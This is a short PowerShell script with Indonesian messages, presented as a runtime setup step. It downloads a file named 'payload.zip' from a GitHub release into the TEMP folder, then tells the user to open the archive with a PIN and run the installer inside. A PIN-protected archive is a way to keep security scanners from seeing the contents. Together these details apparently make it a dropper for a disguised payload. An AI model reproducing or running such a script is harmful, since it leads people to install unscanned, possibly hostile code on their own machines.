$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-3h.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/webburo-spring/peroxy-3h/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
